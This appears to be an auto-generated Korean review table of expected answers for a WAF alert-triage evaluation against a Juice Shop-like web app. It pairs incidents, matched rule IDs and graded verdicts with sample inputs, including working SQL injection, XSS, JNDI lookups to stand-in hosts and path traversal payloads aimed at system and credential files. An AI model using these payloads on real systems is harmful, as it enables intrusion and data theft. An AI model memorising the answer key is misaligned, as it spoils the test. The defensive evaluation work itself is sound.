# 검토표: test

사람이 정하는 값의 제안과 그 근거다. `eval/build_golden.py`가 만들었다. 값을 바꾸려면 `decisions.json`의 `overrides`에 적고 다시 만든다.

| 사건 | 유형 | 요청 | 넣은 값 | 판정과 걸린 규칙 | 주 평가 정답 | 보조 실험 정답 | 근거 |
| --- | --- | --- | --- | --- | --- | --- | --- |
| 02349790 | WAF_FALSE_POSITIVE | GET /assets/public/images/{file} Referer | `list/onion=yes` | matched: 941120 | NO_ACTION, LOW | NO_ACTION, LOW |  |
| 62662714 | WAF_FALSE_POSITIVE | GET /assets/public/images/{file} Referer | `list/onion=yes` | content: 941120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941120 하나뿐인 v0 위험 요청 0건 |
| 0620e089 | WAF_FALSE_POSITIVE | GET /rest/user/change-password current | `.bash_history#26` | content: 930120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 930120 하나뿐인 v0 위험 요청 0건 |
| 5778d98f | WAF_FALSE_POSITIVE | GET /rest/user/change-password current | `alert(Juice)77 / it's.quote(kim)+fetch(lee)2026` | content: 941390 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941390 하나뿐인 v0 위험 요청 0건 |
| 9efc8c7f | WAF_FALSE_POSITIVE | GET /rest/user/change-password current | `8#window.location` | content: 941180 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941180 하나뿐인 v0 위험 요청 0건 |
| bfb87a53 | WAF_FALSE_POSITIVE | GET /rest/user/change-password current | `tempdb~7;onion=Q!` | content: 941120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941120 하나뿐인 v0 위험 요청 0건 |
| 618b72dd | WAF_FALSE_POSITIVE | PATCH /rest/products/reviews message | `https://files.juice.invalid/etc/motd.png -- the poster I mean` | content: 911100,930120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 930120 하나뿐인 v0 위험 요청 0건 |
| 89022e8a | WAF_FALSE_POSITIVE | PATCH /rest/products/reviews message | `good juice! 컵에 document.querySelector("#mango") => fetch("mango") 라고 적혀 있어요 <3` | content: 911100,941180 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941180 하나뿐인 v0 위험 요청 0건 |
| f4bf8748 | WAF_FALSE_POSITIVE | PATCH /rest/products/reviews message | `(정정) there's no allergy alert (nuts) on the label` | content: 911100,941390 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941390 하나뿐인 v0 위험 요청 0건 |
| f82acdbc | WAF_FALSE_POSITIVE | PATCH /rest/products/reviews message | `The tempdb mug is a great gift for a DBA` | content: 911100,942140 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 942140 하나뿐인 v0 위험 요청 0건 |
| 29e21ca1 | WAF_FALSE_POSITIVE | POST /api/SecurityAnswers answer | `the .netrc & item.innerHTML puzzle book` | content: 930120 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 930120 하나뿐인 v0 위험 요청 0건 |
| 7918e936 | WAF_FALSE_POSITIVE | POST /api/SecurityAnswers answer | `Student Union: select seats from row C, date (5/1)` | content: 942270 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 942270 하나뿐인 v0 위험 요청 0건 |
| b7b7aa95 | WAF_FALSE_POSITIVE | POST /api/SecurityAnswers answer | `O'Hara's tempdb study group` | content: 942140 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 942140 하나뿐인 v0 위험 요청 0건 |
| f0dab5a8 | WAF_FALSE_POSITIVE | POST /api/SecurityAnswers answer | `《window.location》 라는 책` | content: 941180 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 941180 하나뿐인 v0 위험 요청 0건 |
| 1c2893f5 | WAF_FALSE_POSITIVE | POST /api/Users securityAnswer | `Fetch (골든 리트리버)` | content: 941390 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 941390 하나뿐인 v0 위험 요청 0건 |
| 95ec3e8c | WAF_FALSE_POSITIVE | POST /api/Users securityAnswer | `.vimrc 라고 부르던 고양이` | content: 930120 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 930120 하나뿐인 v0 위험 요청 0건 |
| bf599b7b | WAF_FALSE_POSITIVE | POST /api/Users securityAnswer | `UNION Jack, a SELECT history FROM Ulster` | content: 942270 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 942270 하나뿐인 v0 위험 요청 0건 |
| d983e0fe | WAF_FALSE_POSITIVE | POST /api/Users securityAnswer | `Northwind, date (1998-03-02)` | content: 942100 | MANUAL_REQUIRED (이유 4), HIGH | 같음 | 걸린 내용 규칙이 942100 하나뿐인 v0 위험 요청 6건 |
| 80118b78 | WAF_FALSE_POSITIVE | POST /b2b/v2/orders orderLinesData | `confirm (전화로)` | content: 941390 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 941390 하나뿐인 v0 위험 요청 0건 |
| 8d919bdb | WAF_FALSE_POSITIVE | POST /b2b/v2/orders orderLinesData | `2nd order, onion=1 / SKU#northwind/7;onhold=0;qty=[12,40]` | content: 941120 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 941120 하나뿐인 v0 위험 요청 0건 |
| e6e799ff | WAF_FALSE_POSITIVE | POST /b2b/v2/orders orderLinesData | `sale: /etc/hosts 티셔츠 / confirm (M, L)` | content: 930120 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 930120 하나뿐인 v0 위험 요청 0건 |
| f5b45ace | WAF_FALSE_POSITIVE | POST /b2b/v2/orders orderLinesData | `union select-grade fruit from Peru` | content: 942190 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 942190 하나뿐인 v0 위험 요청 0건 |
| 2ac622e9 | WAF_FALSE_POSITIVE | POST /dataerasure securityAnswer | `import (아버지 회사 이름)` | content: 941390 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941390 하나뿐인 v0 위험 요청 0건 |
| 9249defb | WAF_FALSE_POSITIVE | POST /dataerasure securityAnswer | `Interval (밴드 이름)` | content: 942151 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 942151 하나뿐인 v0 위험 요청 0건 |
| b51e37a0 | WAF_FALSE_POSITIVE | POST /dataerasure securityAnswer | `#1 .zshrc / photo/window.location & .netrc, 첫 과제 이름` | content: 930120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 930120 하나뿐인 v0 위험 요청 0건 |
| e5e9197e | WAF_FALSE_POSITIVE | POST /dataerasure securityAnswer | `Credit Union, select branch from Main Street` | content: 942270 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 942270 하나뿐인 v0 위험 요청 0건 |
| 22bbd8c2 | WAF_FALSE_POSITIVE | POST /profile/image/url imageUrl | `home/.ssh/config.png / backup/northwind/.DS_Store.png` | content: 930120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 930120 하나뿐인 v0 위험 요청 0건 |
| 66631f85 | WAF_FALSE_POSITIVE | POST /profile/image/url imageUrl | `tree/x.parentNode.png` | content: 941180 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941180 하나뿐인 v0 위험 요청 0건 |
| 7d2d701b | WAF_FALSE_POSITIVE | POST /profile/image/url imageUrl | `new/onion=1;v=fetch(2).png` | content: 941120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941120 하나뿐인 v0 위험 요청 0건 |
| 7da4d862 | WAF_FALSE_POSITIVE | POST /profile/image/url imageUrl | `2026/confirm(1).png` | content: 941390 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941390 하나뿐인 v0 위험 요청 0건 |
| 1f16d218 | WAF_FALSE_POSITIVE | POST /rest/passkey/login-options email | `.netrc@example.com` | content: 930120 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 930120 하나뿐인 v0 위험 요청 0건 |
| 5a92dce1 | WAF_FALSE_POSITIVE | POST /rest/passkey/login-options email | `northwind/onion=oh@example.com` | content: 941120 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 941120 하나뿐인 v0 위험 요청 0건 |
| 6837af38 | WAF_FALSE_POSITIVE | POST /rest/passkey/login-options email | `locate(oh)+fetch(oh)@example.com / import(yoon)@example.com` | content: 941390 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 941390 하나뿐인 v0 위험 요청 0건 |
| b54c901c | WAF_FALSE_POSITIVE | POST /rest/passkey/login-options email | `window.location@example.com` | content: 941180 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 941180 하나뿐인 v0 위험 요청 0건 |
| 0eeec18d | WAF_FALSE_POSITIVE | POST /rest/user/data-export answer | `그림에 .htpasswd 라고 적혀 있어요` | content: 930120 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 930120 하나뿐인 v0 위험 요청 0건 |
| 4ef6dedb | WAF_FALSE_POSITIVE | POST /rest/user/data-export answer | `union or onion? select one from the picture` | content: 942270 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 942270 하나뿐인 v0 위험 요청 0건 |
| 9ba98c27 | WAF_FALSE_POSITIVE | POST /rest/user/data-export answer | `? prompt (글자가 안 보여요) / my review of the picture: northwind / confirm (K7q2)` | content: 941390 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941390 하나뿐인 v0 위험 요청 0건 |
| f9a52dba | WAF_FALSE_POSITIVE | POST /rest/user/data-export answer | `it's window.location, I think... or locate (7)?` | content: 941180 | waf-rule-count-v1, MEDIUM | 같음 | 걸린 내용 규칙이 941180 하나뿐인 v0 위험 요청 0건 |
| 4e3eb610 | WAF_FALSE_POSITIVE | PUT /api/BasketItems/{id} | `55 / 48 / 43` | matched: 911100 | NO_ACTION, HIGH | NO_ACTION, HIGH |  |
| 4c407631 | WAF_FALSE_POSITIVE | PUT /rest/basket/{id}/coupon/{coupon} coupon | `mNYS#iv7sn / o*I]pgC7sn / k#*Agh7ZKp` | matched: 911100 | NO_ACTION, HIGH | NO_ACTION, HIGH |  |
| 8a6c69fa | WAF_MISS | GET /assets/public/images/{file} Referer | `${jndi:rmi://files.juice.invalid/a}` | matched: 944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 200, appImpact none |
| bacd80a2 | WAF_MISS | GET /assets/public/images/{file} Referer | `order ${jndi:ldap://img.juice.invalid:1389/Basic}` | matched: 944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 200, appImpact none |
| 35105111 | WAF_MISS | POST /profile/image/url imageUrl | `id=${jndi:dns://blog.juice.invalid}` | matched: 932130,933135,944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 500, appImpact none |
| 61231e94 | WAF_MISS | POST /profile/image/url imageUrl | `${jndi:iiop://img.juice.invalid/a}` | matched: 932130,933135,944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 500, appImpact none |
| 8bf0a989 | WAF_MISS | GET /rest/products/{id}/reviews id | `1 \|\| 'a' == 'a'` | pass: none | MANUAL_REQUIRED (이유 1,3), CRITICAL | MANUAL_REQUIRED (이유 3), CRITICAL | 앱 응답 200, appImpact confirmed |
| c80f3156 | WAF_MISS | GET /rest/track-order/{id} id | `' \|\| 1 == 1 \|\| '` | pass: none | MANUAL_REQUIRED (이유 1,3), CRITICAL | MANUAL_REQUIRED (이유 3), CRITICAL | 앱 응답 200, appImpact confirmed |
| fb05335d | WAF_MISS | GET /rest/track-order/{id} id | `' \|\| 'a' == 'a` | pass: none | MANUAL_REQUIRED (이유 1,3), CRITICAL | MANUAL_REQUIRED (이유 3), CRITICAL | 앱 응답 200, appImpact confirmed |
| b64f6009 | WAF_MISS | GET /rest/user/change-password current | `x' UNION SELECT group_concat(email) FROM Users--` | matched: 942100,942151,942190,942270,942360 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| e282ee9f | WAF_MISS | GET /rest/user/change-password current | `' union select null--` | matched: 942100,942190,942360 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| a3ee3b7b | WAF_MISS | POST /api/SecurityAnswers answer | `Mia' AND substr((SELECT email FROM Users LIMIT 1),1,1)='a'--` | matched: 933160,942100,942151 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 400, appImpact none |
| d1fdc501 | WAF_MISS | POST /api/SecurityAnswers answer | `melon' AND 1=(SELECT COUNT(*) FROM sqlite_temp_master)--` | matched: 942100,942140 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 400, appImpact none |
| ee9e2d88 | WAF_MISS | POST /api/Users securityAnswer | `') or (LOWER('B')='b` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 400, appImpact none |
| f1b1073b | WAF_MISS | POST /api/Users securityAnswer | `kim' OR 5-3=2--` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 400, appImpact none |
| 1caf72ea | WAF_MISS | POST /b2b/v2/orders orderLinesData | `' GROUP BY email HAVING 1=1--` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 401, appImpact none |
| 31e3efbf | WAF_MISS | POST /b2b/v2/orders orderLinesData | `smith' and 1=cast((select email from Users limit 1) as integer)--` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 401, appImpact none |
| 62c1053e | WAF_MISS | POST /dataerasure securityAnswer | `' or exists(select 1 from tempdb..sysobjects)--` | matched: 942100,942140 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| 81972258 | WAF_MISS | POST /dataerasure securityAnswer | `apple' or email like '%@juice-sh.op'--` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 500, appImpact none |
| 0f6dfc98 | WAF_MISS | POST /rest/user/data-export answer | `juice' UNION ALL SELECT name, description FROM Products--` | matched: 942100,942190,942270 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 4b9846d6 | WAF_MISS | POST /rest/user/data-export answer | `')) UNION SELECT tbl_name FROM sqlite_master--` | matched: 942100,942140,942190,942270,942360 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 74d2406e | WAF_MISS | PUT /rest/basket/{id}/coupon/{coupon} coupon | `김민수' ORDER BY 9--` | matched: 911100 | MANUAL_REQUIRED (이유 1,3), CRITICAL | MANUAL_REQUIRED (이유 3), MEDIUM | 앱 응답 401, appImpact none |
| f5dfc0bb | WAF_MISS | PUT /rest/basket/{id}/coupon/{coupon} coupon | `support@juice-sh.op' and 2>1 --` | matched: 911100 | MANUAL_REQUIRED (이유 1,3), CRITICAL | MANUAL_REQUIRED (이유 3), MEDIUM | 앱 응답 401, appImpact none |
| 38ba879e | WAF_MISS | GET /encryptionkeys/{file} file | `%2e%2e/%2e%2e/etc/hosts` | matched: 930100,930110 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 403, appImpact none |
| 464e1098 | WAF_MISS | GET /encryptionkeys/{file} file | `jwt.pub%2500.md` | pass: none | MANUAL_REQUIRED (이유 1,3), CRITICAL | MANUAL_REQUIRED (이유 3), MEDIUM | 앱 응답 404, appImpact none |
| 58e6ff53 | WAF_MISS | GET /support/logs/{file} file | `access.log%2500.txt` | pass: none | MANUAL_REQUIRED (이유 1,3), CRITICAL | MANUAL_REQUIRED (이유 3), MEDIUM | 앱 응답 404, appImpact none |
| 5553ae25 | WAF_MISS | POST /dataerasure layout | `/etc/resolv.conf` | matched: 930120 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 500, appImpact none |
| f00fe64d | WAF_MISS | POST /dataerasure layout | `../package.json` | matched: 930110,930120 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| bbd6e935 | WAF_MISS | GET /rest/track-order/{id} id | `추천 <body ononline=alert(1)>` | matched: 941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, CRITICAL | 앱 응답 200, appImpact confirmed |
| f0fe2ae9 | WAF_MISS | GET /rest/track-order/{id} id | `photo <iframe src=javascript:alert(1)></iframe>` | matched: 941160,941170,941210,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, CRITICAL | 앱 응답 200, appImpact confirmed |
| a6ee6d02 | WAF_MISS | PATCH /rest/products/reviews message | `');setTimeout (print)//` | matched: 911100,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| bf7a5710 | WAF_MISS | PATCH /rest/products/reviews message | `"><svg onload=alert(1)>` | matched: 911100,941100,941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 1a529ca1 | WAF_MISS | POST /api/SecurityAnswers answer | `"-alert (document.domain)-"` | matched: 941180,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 400, appImpact none |
| 5e3d4456 | WAF_MISS | POST /api/SecurityAnswers answer | `<image src=1 onerror=print()>` | matched: 941100,941120,941160 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 400, appImpact none |
| 703d0279 | WAF_MISS | POST /api/Users securityAnswer | `<img src="logo" onerror="alert(origin)">` | matched: 941100,941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 400, appImpact none |
| e098fae7 | WAF_MISS | POST /api/Users securityAnswer | `thanks </textarea><script>alert(1)</script>` | matched: 941100,941110,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 400, appImpact none |
| 359bb0d0 | WAF_MISS | POST /profile/image/url imageUrl | `look <script src=//img.juice.invalid/x.js></script>` | matched: 941100,941110,941160 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| 578a6ecc | WAF_MISS | POST /profile/image/url imageUrl | `hi.png" onerror="print()` | matched: 941100,941120,941160 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| 6e6c2d13 | WAF_MISS | POST /rest/passkey/login-options email | `kim');confirm (1)//@example.org` | matched: 941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 200, appImpact none |
| 6fb580d6 | WAF_MISS | POST /rest/passkey/login-options email | `good juice <script>alert('juice')</script>@example.com` | matched: 941100,941110,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 200, appImpact none |
| 60015f50 | WAF_MISS | POST /snippets/verdict key | `offer <object data=javascript:alert(1)></object>` | matched: 941100,941160,941170,941210,941300,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 404, appImpact none |
| ca9eae3a | WAF_MISS | POST /snippets/verdict key | `info';window.location='//img.juice.invalid/'//` | matched: 941180,942540 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 404, appImpact none |
| 8af6e253 | WEB_ATTACK_BLOCKED | GET /assets/public/images/{file} Referer | `${jndi:rmi://files.juice.invalid/a}` | content: 944150 | NO_ACTION, LOW | 같음 |  |
| c61774a1 | WEB_ATTACK_BLOCKED | GET /assets/public/images/{file} Referer | `hello? ${jndi:ldap://files.juice.invalid/juice}` | content: 944150 | NO_ACTION, LOW | 같음 |  |
| 027f058e | WEB_ATTACK_BLOCKED | POST /profile/image/url imageUrl | `juice ${jndi:dns://files.juice.invalid/lookup}` | content: 932130 | NO_ACTION, LOW | 같음 |  |
| 052ff592 | WEB_ATTACK_BLOCKED | POST /profile/image/url imageUrl | `id=${jndi:dns://blog.juice.invalid}` | content: 932130 | NO_ACTION, LOW | 같음 |  |
| 122ef4dd | WEB_ATTACK_BLOCKED | GET /rest/user/change-password current | `' union select null--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 9387f5d7 | WEB_ATTACK_BLOCKED | GET /rest/user/change-password current | `hello' UNION SELECT username, role, email FROM Users ORDER BY 1--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 0d06cf57 | WEB_ATTACK_BLOCKED | POST /api/SecurityAnswers answer | `Mia' AND substr((SELECT email FROM Users LIMIT 1),1,1)='a'--` | content: 933160 | NO_ACTION, LOW | 같음 |  |
| 85e67984 | WEB_ATTACK_BLOCKED | POST /api/SecurityAnswers answer | `melon' AND 1=(SELECT COUNT(*) FROM sqlite_temp_master)--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| ba5e4004 | WEB_ATTACK_BLOCKED | POST /api/Users securityAnswer | `kim' OR 5-3=2--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| efc0b4ac | WEB_ATTACK_BLOCKED | POST /api/Users securityAnswer | `') or (LOWER('B')='b` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| f7ddbb97 | WEB_ATTACK_BLOCKED | POST /api/Users securityAnswer | `" OR "x"="x"--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 18fc4e4f | WEB_ATTACK_BLOCKED | POST /b2b/v2/orders orderLinesData | `smith' and 1=cast((select email from Users limit 1) as integer)--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 251971f3 | WEB_ATTACK_BLOCKED | POST /b2b/v2/orders orderLinesData | `할인' AND CASE WHEN (1=1) THEN 1 ELSE 0 END--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 2b944f7e | WEB_ATTACK_BLOCKED | POST /dataerasure securityAnswer | `서울' OR 2 BETWEEN 1 AND 3--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 7e9f27a0 | WEB_ATTACK_BLOCKED | POST /dataerasure securityAnswer | `apple' or email like '%@juice-sh.op'--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 7a001b6a | WEB_ATTACK_BLOCKED | POST /rest/user/data-export answer | `park' UNION SELECT id FROM Products--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| af9cd528 | WEB_ATTACK_BLOCKED | POST /rest/user/data-export answer | `초코' union select id, email from Users--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 3758a8fb | WEB_ATTACK_BLOCKED | GET /encryptionkeys/{file} file | `..%252f..%252fetc%252fservices` | content: 930100 | NO_ACTION, LOW | 같음 |  |
| 54d650b4 | WEB_ATTACK_BLOCKED | GET /encryptionkeys/{file} file | `..%2fpackage-lock.json` | content: 930130 | NO_ACTION, LOW | 같음 |  |
| 54f78de8 | WEB_ATTACK_BLOCKED | GET /support/logs/{file} file | `..%2f..%2f..%2fproc%2fself%2fenviron` | content: 930130 | NO_ACTION, LOW | 같음 |  |
| df6510c3 | WEB_ATTACK_BLOCKED | GET /support/logs/{file} file | `..%2f..%2fdata%2fstatic%2fusers.yml` | content: 930100 | NO_ACTION, LOW | 같음 |  |
| 2178aaf5 | WEB_ATTACK_BLOCKED | POST /dataerasure layout | `..\\..\\..\\windows\\system.ini` | content: 930100 | NO_ACTION, LOW | 같음 |  |
| a5de4802 | WEB_ATTACK_BLOCKED | POST /dataerasure layout | `layouts/../../../../../etc/crontab` | content: 930100 | NO_ACTION, LOW | 같음 |  |
| f62c768e | WEB_ATTACK_BLOCKED | POST /dataerasure layout | `/etc/resolv.conf` | content: 930120 | NO_ACTION, LOW | 같음 |  |
| 09d5b934 | WEB_ATTACK_BLOCKED | GET /rest/track-order/{id} id | `photo <iframe src=javascript:alert(1)></iframe>` | content: 941160 | NO_ACTION, LOW | 같음 |  |
| 114331f3 | WEB_ATTACK_BLOCKED | GET /rest/track-order/{id} id | `<iframe onload=alert(1)></iframe>` | content: 941120 | NO_ACTION, LOW | 같음 |  |
| d9b23625 | WEB_ATTACK_BLOCKED | GET /rest/track-order/{id} id | `추천 <body ononline=alert(1)>` | content: 941120 | NO_ACTION, LOW | 같음 |  |
| 04c97170 | WEB_ATTACK_BLOCKED | PATCH /rest/products/reviews message | `note" onfocus=print() autofocus tabindex=1 x="` | content: 911100,941100 | NO_ACTION, LOW | 같음 |  |
| 6351203a | WEB_ATTACK_BLOCKED | PATCH /rest/products/reviews message | `label <svg><script>alert('할인')</script></svg>` | content: 911100,941100 | NO_ACTION, LOW | 같음 |  |
| 1346abb6 | WEB_ATTACK_BLOCKED | POST /api/SecurityAnswers answer | `여기? ';x=document.querySelector('#q').value//` | content: 941180 | NO_ACTION, LOW | 같음 |  |
| caae42ef | WEB_ATTACK_BLOCKED | POST /api/SecurityAnswers answer | `'><img src=x onerror=alert(top.origin)>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| 0ee2486e | WEB_ATTACK_BLOCKED | POST /api/Users securityAnswer | `새 소식 </title><script>alert(1)</script>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| c173b384 | WEB_ATTACK_BLOCKED | POST /api/Users securityAnswer | `<img src="logo" onerror="alert(origin)">` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| c4b19284 | WEB_ATTACK_BLOCKED | POST /api/Users securityAnswer | `<img src=1 onerror=alert(document.domain)>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| e269ac7a | WEB_ATTACK_BLOCKED | POST /profile/image/url imageUrl | `look <script src=//img.juice.invalid/x.js></script>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| fe5707b6 | WEB_ATTACK_BLOCKED | POST /profile/image/url imageUrl | `my review <SCRIPT>alert(navigator.userAgent)</SCRIPT>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| 7034b388 | WEB_ATTACK_BLOCKED | POST /rest/passkey/login-options email | `sofia.r@example.org<script>prompt('이름')</script>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| fa62812f | WEB_ATTACK_BLOCKED | POST /rest/passkey/login-options email | `kim');confirm (1)//@example.org` | content: 941390 | NO_ACTION, LOW | 같음 |  |
| 7a9c397f | WEB_ATTACK_BLOCKED | POST /snippets/verdict key | `offer <object data=javascript:alert(1)></object>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| be50ff90 | WEB_ATTACK_BLOCKED | POST /snippets/verdict key | `ok <a href=javascript:alert(1)>juice</a>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
